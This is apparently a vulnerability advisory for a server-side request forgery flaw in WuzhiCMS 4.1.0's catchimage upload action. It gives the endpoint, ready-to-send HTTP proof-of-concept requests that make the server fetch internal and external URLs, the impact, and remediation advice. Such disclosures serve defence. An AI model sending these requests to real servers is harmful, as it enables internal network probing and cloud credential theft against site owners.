# WuzhiCMS 4.1.0 — SSRF via catchimage (VULN-008)

| Field | Value |
|-------|-------|
| **Vendor** | WuzhiCMS / 五指 CMS |
| **Product** | WuzhiCMS |
| **Version** | 4.1.0 (and likely earlier) |
| **Type** | Server-Side Request Forgery (CWE-918) |
| **Authentication** | None / low (attachment upload module) |

## Summary

The UEditor `catchimage` action fetches remote URLs supplied in `source[]` from the server side. Attackers can probe internal services or cause the server to request arbitrary URLs.

## Affected endpoint

```
POST /index.php?m=attachment&f=index&v=upload&action=catchimage
Parameter: source[]=URL
```

## Proof of Concept

**Internal probe:**

```http
POST /index.php?m=attachment&f=index&v=upload&action=catchimage HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Connection: close

source[]=http://127.0.0.1:8088/res/css/bootstrap.min.css
```

**External fetch:**

```http
POST /index.php?m=attachment&f=index&v=upload&action=catchimage HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Connection: close

source[]=https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png
```

**Note:** Response may be `{"state":"ERROR","list":[]}` depending on environment; SSRF request is still initiated server-side (verify via out-of-band or internal logging).

## Impact

- Scan/access internal network services (metadata, Redis, admin panels).
- Potential cloud metadata credential theft in cloud deployments.

## Remediation

- Block private IP ranges and link-local addresses in URL fetcher.
- Require authentication; validate URL scheme and destination.

## References

- Verified on WuzhiCMS 4.1.0 (2026-05-29, partial confirmation)
- Full PoC report: `POC_VERIFICATION_REPORT.md` §SSRF
